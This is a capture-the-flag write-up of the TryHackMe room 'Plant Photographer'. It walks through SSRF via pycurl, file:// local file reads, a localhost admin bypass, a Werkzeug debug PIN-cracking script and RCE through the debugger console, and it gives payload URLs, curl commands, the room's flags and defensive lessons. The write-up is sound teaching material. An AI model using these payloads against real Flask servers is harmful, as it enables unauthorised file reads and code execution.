---
tags:
  - CTF
  - TryHackMe
  - writeup
  - flask
  - lfi
  - rce
  - ssrf
  - web
  - werkzeug
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{Hello_Im_just_an_API_key}
---

# Plant Photographer — TryHackMe

## Room Info
- **Room:** Plant Photographer v1.0 (TryHackMe)
- **Difficulty:** Medium
- **Target:** Flask/Python web app (plant photographer portfolio)
- **Attack Chain:** SSRF → LFI → Werkzeug PIN Crack → RCE

---

## Flags

| Flag | Value |
|------|-------|
| API Key | `THM{Hello_Im_just_an_API_key}` |
| Admin Section | `thm{c4n_i_haz_flagz_plz?}` |
| Web Directory | `THM{SSRF2RCE_2_1337_4_M3}` |

---

## Enumeration
- Port 80: Werkzeug/0.16.0 (Python 3.10.7) -- Flask dev server exposed in production
- Port 22: SSH
- Gobuster found: `/admin` (localhost only), `/console` (Werkzeug debugger, PIN locked), `/download` (SSRF vector)

---

## Vulnerability 1 -- Source Code Disclosure (Werkzeug Debug Mode)

Triggering errors on the `/download` endpoint caused Werkzeug to render full tracebacks including source code. This revealed:

- The API key hardcoded in the source: `THM{Hello_Im_just_an_API_key}`
- The full `app.py` source code
- The pycurl SSRF vector
- Flask running on internal port 8087

---

## Vulnerability 2 -- SSRF via pycurl (`/download`)

The `/download` endpoint passed a user-controlled `server` parameter directly to pycurl with no validation:

```python
crl.setopt(crl.URL, server + '/public-docs-k057230990384293/' + filename)
```

**file:// LFI bypass:** Using `file:///etc/passwd%23` -- the `%23` (`#`) fragments the URL, causing pycurl to read just the file path without appending the route suffix.

**Key files exfiltrated:**

| File | Purpose |
|------|---------|
| `/etc/passwd` | Confirmed running as root |
| `/proc/self/cgroup` | Container ID for Werkzeug PIN |
| `/sys/class/net/eth0/address` | Container MAC for Werkzeug PIN |
| `/usr/src/app/app.py` | Full source code |
| `/usr/local/lib/python3.10/site-packages/werkzeug/debug/__init__.py` | PIN generation algorithm |
| `/usr/local/lib/python3.10/site-packages/flask/app.py` | Flask path confirmation |

---

## Vulnerability 3 -- Admin SSRF Bypass

`/admin` checked `request.remote_addr == '127.0.0.1'` and served `private-docs/flag.pdf`.

**Bypass:** Point pycurl at the Flask app's own internal port:

```
/download?server=http://127.0.0.1:8087/admin%23&id=1
```

pycurl makes the request from localhost, bypassing the IP check. Retrieved `thm{c4n_i_haz_flagz_plz?}`.

---

## Vulnerability 4 -- Werkzeug Debug PIN Crack

### Algorithm (read directly from target source)

```python
import hashlib
from itertools import chain

def gen_pin(public_bits, private_bits):
    h = hashlib.md5()
    for bit in chain(public_bits, private_bits):
        if not bit:
            continue
        if isinstance(bit, str):
            bit = bit.encode('utf-8')
        h.update(bit)
    h.update(b'cookiesalt')
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]
    return '-'.join([num[:3], num[3:6], num[6:]])
```

### Key Insights

> [!important] MAC Address
> `uuid.getnode()` reads the **container's own** `eth0` MAC via `/sys/class/net/eth0/address`, NOT the gateway MAC visible in the ARP table. This was the critical mistake in early attempts.

> [!important] machine_id Priority
> Werkzeug reads `/proc/self/cgroup` first line, splits on `/docker/`, and takes the container hash. It does NOT use `/etc/machine-id` or `boot_id` when running in Docker.

### Values Used

```
username:     root
modname:      flask.app
appname:      Flask
flask_path:   /usr/local/lib/python3.10/site-packages/flask/app.py
mac_decimal:  2485378088962  (from 02:42:ac:14:00:02)
machine_id:   77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca
```

### Data Collection Commands

```bash
# Container's own MAC (NOT gateway ARP)
curl -s "http://<TARGET>/download?server=file:///sys/class/net/eth0/address%23&id=1"

# Container ID from cgroup (first line only, after /docker/)
curl -s "http://<TARGET>/download?server=file:///proc/self/cgroup%23&id=1" | head -1

# Confirm Flask path
curl -s "http://<TARGET>/download?server=file:///proc/self/cmdline%23&id=1" | tr '\0' ' '
```

---

## RCE via Werkzeug Console

With PIN unlocked, `/console` provides a live Python REPL as root:

```python
import os
os.listdir('/usr/src/app')
# ['requirements.txt', 'Dockerfile', 'templates', 'public-docs',
#  'private-docs', 'static', 'app.py', 'flag-982374827648721338.txt']

open('/usr/src/app/flag-982374827648721338.txt').read()
# 'THM{SSRF2RCE_2_1337_4_M3}\n'
```

---

## Key Lessons

> [!tip] Never run Flask with `debug=True` in production
> Exposes source code, full tracebacks, and a PIN-protected Python RCE console. The PIN is crackable from information readable via LFI.

> [!tip] pycurl follows `file://` URLs
> Any server-side curl/requests call with user-controlled URL is a potential LFI vector. The `%23` fragment trick bypasses path suffix appending.

> [!tip] IP-based access control is bypassable via SSRF
> Localhost checks (`request.remote_addr == '127.0.0.1'`) are meaningless if the app makes outbound HTTP requests using user-supplied URLs.

> [!tip] Werkzeug PIN uses container MAC, not gateway MAC
> In Docker environments, `uuid.getnode()` reads the container's own interface. Always verify with `/sys/class/net/eth0/address`, not ARP.

> [!tip] Read the actual source before guessing PIN inputs
> The Werkzeug `debug/__init__.py` is readable via LFI and contains the exact algorithm. Read it first to avoid burning PIN attempts on wrong combinations.

---


---

## Lessons Learned

**Container security** — containers are not security boundaries. Always enumerate container networking and escape paths.

## Tools Used

- `nmap`, `gobuster`, `curl`
- Python3 for PIN calculation

---

## Tags

#ctf #thm #tryhackme #ssrf #lfi #werkzeug #flask #rce #web

---

*TryHackMe — Plant Photographer | Pwned*
